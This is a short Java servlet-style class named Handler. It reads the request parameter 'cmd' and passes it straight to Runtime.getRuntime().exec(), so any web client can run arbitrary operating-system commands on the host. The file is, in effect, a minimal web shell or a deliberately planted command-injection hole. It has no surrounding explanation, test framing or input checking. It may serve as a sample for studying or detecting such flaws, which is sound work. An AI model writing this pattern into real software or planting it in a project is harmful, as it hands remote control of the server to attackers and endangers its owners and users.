public class Handler {
  public void handle(javax.servlet.http.HttpServletRequest request) throws Exception {
    String cmd = request.getParameter("cmd");
    Runtime.getRuntime().exec(cmd);
  }
}
